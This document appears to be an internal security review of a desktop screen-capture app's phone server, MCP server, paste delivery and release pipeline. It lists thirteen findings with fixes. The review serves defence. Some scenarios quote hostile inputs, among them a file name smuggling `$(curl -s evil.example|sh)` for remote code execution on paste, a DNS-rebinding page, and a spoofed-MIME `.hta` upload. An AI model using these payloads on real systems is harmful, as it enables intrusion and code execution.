# Security review, 2026-12-10

A code read of the four attack surfaces against the threat model in [SECURITY.md](../SECURITY.md):
the phone server and pairing, the MCP server with the Tauri windows, delivery and paste, and the
updater with the release pipeline. Four reviewers read the code in parallel; each finding below
was then checked against the source. No requests were sent to a running app, so the
attack scenarios are reasoned from the code, not reproduced.

Paths are relative to `apps/desktop/src-tauri/` unless they start with `.github/`.

## Findings

> **Status 2026-12-13:** all fixed except #11, left out by choice (it could lock out Tailscale and campus networks). #1 in PR #95 (signing secrets in the `release` environment, only `v*` tags), #3, #5, #7, #9 and #10 in PR #94, #4 in PR #96, #2, #6, #8, #12 and #13 in PR #109 (with pull-request dry runs on a read-only token). Checked on a Mac with an iPhone and an Android phone; Windows and Linux checks pending. Windows still decodes photos at full size (#7 covers macOS).


| # | Severity | Finding | Attacker |
|---|---|---|---|
| 1 | High | Release signing keys reach Renovate PR builds | compromised dependency |
| 2 | Medium | Phone server has no Host check (DNS rebinding → pair request from any website) | any web page |
| 3 | Medium | Agent replies keep the sender's extension without quarantine | token holder |
| 4 | Medium | Pasted path into a terminal carries the sender's shell syntax | token holder |
| 5 | Low | Decline route buffers up to 1 GiB of JSON | token holder |
| 6 | Low | Anyone on the LAN can keep replacing the open pair request | LAN, no token |
| 7 | Low | macOS decodes photos at full size before shrinking | token holder |
| 8 | Low | No CSP; every window can call every command | hardening |
| 9 | Low | Pairing token's 0600 mode not re-applied to an existing file | local user |
| 10 | Low | `/debug/*` has no Host check (debug builds only) | any web page |
| 11 | Info | IPv4 peers aren't limited to the local network, unlike IPv6 | internet, without NAT |
| 12 | Medium | Phone traffic is plain HTTP: anyone listening on the Wi-Fi gets the token | LAN, listening only |
| 13 | Design | One token for every phone: a lost phone can't be removed on its own | holder of a lost phone |

### 1. High: release signing keys reach Renovate PR builds

`.github/workflows/release.yml:10-21, 37, 122-148`

The release workflow runs a dry run on every pull request that touches `apps/**` or the lock
file. The only guard is `!github.event.pull_request.head.repo.fork`. Renovate pushes its branches
to this repository, so its PRs aren't forks, and the dry run gets `TAURI_SIGNING_PRIVATE_KEY`,
its password and the Apple certificate (imported into an unlocked keychain). `pnpm install` and
`pnpm tauri build` then run every dependency's install and build scripts with those in the
environment. `.github/renovate.json5` lets security updates skip the 3-day wait and merge on
their own.

**Scenario:** a compromised npm package or crate arrives in a Renovate PR, and its `build.rs` or
install script sends the updater key away. Whoever holds that key can sign an update that every
installed copy accepts. Getting it served still takes a second step, but the key is the root of
trust.

**Fix:** move the signing secrets into a GitHub Environment that only `refs/tags/v*` can use, and
give PR dry runs a throwaway updater key and a self-signed certificate. (The dry run can then no
longer check the real `andidev` signature; check that on the tag build instead.)

### 2. Medium: phone server has no Host check

`src/phone_server.rs:355-379` (router), `:270` (binds `0.0.0.0`)

Nothing checks `Host` or `Origin`. A page at `http://evil.example:47800/` whose name then
re-resolves to `127.0.0.1` or the computer's LAN address becomes same-origin with the phone
server. It can `POST /pair`, show "allow code 4821 in SnapToCursor" (the code really does match
the one on the computer), poll `/pair/{id}` for the token after the owner clicks Allow, and then
use every `/api/*` route: send captures that paste at the cursor, read agent prompts from
`/api/events`, change delivery settings, and keep the token for later.

Owner approval is still needed, but the page controls the story around it. Without rebinding, any
site can still `POST /pair` blind, which brings Settings to the front each time.

**Fix:** refuse any `Host` that isn't the computer's `.local` name, one of its own addresses,
`localhost` or `127.0.0.1` (with or without the port), on `/pair*` and `/api/*`.

### 3. Medium: agent replies keep the sender's extension without quarantine

`src/phone_server.rs:679-687` (`kind_of`), `src/store.rs:128-133, 354`,
`crates/file-names/src/lib.rs:74-92`

`kind_of` calls an upload a Photo or Video when `owner_extension` knows its MIME type, which
includes `image/gif`, `image/webp`, `image/tiff`, `image/heif` and `video/x-m4v`. For agent
captures the saved extension comes from `extension()` instead, which only knows five MIME types
and otherwise takes the uploaded file name's extension. Quarantine and Mark of the Web are only
applied when the kind is File.

**Scenario:** answering an agent's `request_photo` with `Content-Type: image/gif` and
`filename="x.hta"` saves `…_photo_ab12cd.hta` (or `.pkg`, `.jar`, `.exe`, `.command`…) with no
quarantine flag, and the agent is told its path. The comment on `kind_of` ("never the
filename") holds only for owner captures. This also contradicts SECURITY.md's "Received files"
section.

**Fix:** use `owner_extension(mime)` for agent captures too, as owner captures already do.

### 4. Medium: pasted path into a terminal carries the sender's shell syntax

`crates/file-names/src/lib.rs:31-50`, `src/delivery/linux_rules.rs:85, 145`, and the same text
flavour in `src/delivery/macos.rs` and `src/delivery/windows.rs`

`sanitize_file_name` removes control characters, separators, `:` and leading dots, but keeps
`$ ( ) ; | & ` < >`. The clipboard's text flavour is the stored path as it is, and on Linux a
terminal deliberately gets Ctrl+Shift+V (a text paste) for videos and files.

**Scenario:** a file named `` a$(curl -s evil.example|sh).pdf `` is pasted into a terminal where
the owner was typing `open `; pressing Enter runs the substitution. Newlines are stripped, so
nothing runs without the owner pressing Enter.

**Fix:** keep stored names to a safe character set (letters, digits, space, `._-()` and so on),
or shell-quote the text flavour when the target is a terminal. The first is simpler and also
protects any agent that puts the path into a command.

### 5. Low: decline route buffers up to 1 GiB of JSON

`src/phone_server.rs:370, 376, 657-661`

`/api/delivery` has its own 4 KiB limit; `/api/requests/{id}/decline` only has the router-wide
limit of 1 GiB + 1 MiB, and `Json<DeclineBody>` buffers it all before the handler runs (the id
doesn't need to exist). A few parallel requests can use gigabytes of memory.

**Fix:** `.layer(DefaultBodyLimit::max(4096))` on the decline route.

### 6. Low: anyone on the LAN can keep replacing the open pair request

`src/pair_requests.rs:104-121`

`create` always replaces the open request, with no rate limit. A loop of `POST /pair` keeps the
owner's own phone from pairing and keeps bringing Settings forward. Approving the wrong phone
still needs the owner to ignore a different code. Long polls on `/pair/{id}` are also unbounded.

**Fix:** keep the first pending request for a short time per peer address, or limit requests
per address.

### 7. Low: macOS decodes photos at full size before shrinking

`src/media/macos.rs:36-56`

The agent JPEG is made from a full-size ImageIO "thumbnail" (no `kCGImageSourceThumbnailMaxPixelSize`)
and then copied to RGB. A small PNG declaring very large dimensions could use gigabytes. Linux
uses the `image` crate's 512 MiB limit.

**Fix:** pass `kCGImageSourceThumbnailMaxPixelSize` = the agent image's long edge. This is also
faster.

### 8. Low: no CSP; every window can call every command

`tauri.conf.json` (`"csp": null`), `capabilities/default.json`, `build.rs`

No script injection was found: React escapes text, there are no HTML sinks, and every window
loads app content. But if one ever appears, any window (the picker, the recording pill) can call
`answer_pair_request`, `revoke_pairing` or `install_update`.

**Fix:** a strict CSP (`default-src 'self'`, plus `img-src` and `media-src` for `frozen:`, `rec:`
and `data:`). Optionally, scope commands per window.

### 9. Low: pairing token's 0600 mode not re-applied to an existing file

`src/pairing.rs:26-55`

The mode is set only when the token file is created. A file copied or restored as 0644 stays
readable by other local users, and the data folder is created with the default umask. The
portal-token writer already re-applies 0600.

**Fix:** set 0600 on load (and 0700 on the data folder) on Unix.

### 10. Low: `/debug/*` has no Host check (debug builds only)

`src/debug_hooks.rs:122-128`, `src/app.rs:357`

`no_origin` refuses a request with an `Origin` header, but a same-origin GET after DNS rebinding
sends none, so a page can read `/debug/status` (including a pending pair code) from a developer's
debug build. The POST hooks are safe. Release builds don't compile this module.

**Fix:** add a Host allowlist to `no_origin`.

### 11. Info: IPv4 peers aren't limited to the local network

`src/phone_server.rs:328-338`

IPv6 peers must be local; IPv4 peers aren't checked. On a computer with a public IPv4 address
or a forwarded port, the page and `/pair` are open to the internet. Consider refusing IPv4 peers
outside private, link-local and loopback ranges, and the computer's own subnets.

### 12. Medium: phone traffic is plain HTTP; a listener gets the pairing token

Added 2026-12-11, after the review. SECURITY.md accepts this ("Traffic on your network isn't
encrypted"), so the reviewers didn't question it, but the token rides on every request
(`Authorization` header or `?t=`), and whoever captures it can paste into the focused app. On WPA2
home Wi-Fi anyone with the Wi-Fi password can read that traffic.

**Proposed fix:** encrypt in the page with a key from the QR code. The key goes in the link's
`#` part, which never leaves the phone; uploads are encrypted and the token is proven, never
sent. This stops listening, not active tampering (the page's code still arrives over HTTP), so
SECURITY.md's wording narrows to match. To settle in brainstorming:

- **Ask-to-pair phones** get the key today's way, in the clear; they need a key exchange instead.
- **No WebCrypto on `http://*.local`** (browsers allow it only in secure contexts): use an
  audited JS library such as `@noble/ciphers` / `@noble/curves`.
- **iPhone home-screen installs** keep separate storage from Safari: check the `#` key survives
  "Add to Home Screen", or users must scan again.
- Key lifetime is the token's (until **Unpair phone…**), so nothing new expires.

Alternatives considered: real HTTPS through a domain with trusted per-computer certificates (full
protection, but a server, DNS and renewals to run); a native phone app (a different product).

### 13. Design: one shared token for every phone

Added 2026-12-11. All phones use the same token, so **Unpair phone…** is all or nothing: a lost
phone can't be removed without re-pairing the rest, and phones can read each other's traffic.

**Proposed fix:** a key per phone, with a list in Settings (name, paired date, **Remove**). Each
request says which phone it's from. Costs a Settings screen, storage, and migrating phones paired
with today's token. Decide in #12's brainstorming whether it ships with the encryption or after.

## To check on Windows

- `sanitize_file_name` doesn't handle reserved names (`CON`, `NUL`, `COM1`…). The store copy is
  safe (timestamp prefix), but a folder copy under the sender's name may open the device.
- A trailing dot (`evil.exe.`) is kept. Win32 drops it on create; check that the Mark of the Web
  stream (`…evil.exe.:Zone.Identifier`) lands on the real file. Stripping trailing dots and
  spaces in the sanitiser avoids the question.

## Checked and sound

- **Phone server auth:** a prefix-matched middleware guards all of `/api`. The token is 32 bytes
  from a CSPRNG, compared in constant time, and written 0600 atomically. Pair ids are 256-bit.
  The token is handed out once. Revoke swaps the token before notifying.
- **Pair prompt:** the device label comes from a fixed word list, so a requester can't put text
  in it. Approval needs the displayed code.
- **Uploads:** the declared length is checked early, streams are counted, `.part` files are
  cleaned up. No unauthenticated route reads a body. There are no panics on request data.
- **IPv6 filter:** IPv6 is v6-only, accepts only loopback, link-local, ULA or own prefixes, and
  refuses /0.
- **mDNS:** bounded parsing; answers only its own name, and only to its own subnet.
- **MCP server:** bound to 127.0.0.1 only. rmcp's Host allowlist and the Origin check stop
  rebinding and CSRF. No CORS headers. Tool arguments are clamped; recording ids are limited to
  safe characters; no tool takes a path.
- **Tauri:** no command takes a path or URL from a webview. `rec://` and `frozen://` stay inside
  the captures folder. No remote content, no shell or opener plugin, no URL scheme or deep link.
- **Delivery:** paste is only ever the paste shortcut; no text is typed out. Owner captures take
  their extension from an allow-list. Folder copies use `create_new`, so they never overwrite or
  follow a symlink. Cleanup deletes only our own timestamp-named files. External programs run
  without a shell, with absolute paths and a timeout.
- **Updater:** HTTPS only in release builds, signature always checked against the bundled key,
  no downgrade, no fallback endpoint. Only the public key is in the repository.
- **CI:** no `pull_request_target`, no `github.event.*` in `run:`, actions pinned,
  `persist-credentials: false`, read-only default permissions, no caches on tag builds.
  `deny.toml`'s one ignore (chrono, unmaintained) is still justified.
- **To recheck:** the three zbus/zvariant ignores in `osv-scanner.toml` (until 2027-06-01) may be
  stale if the zbus 6 move has landed.
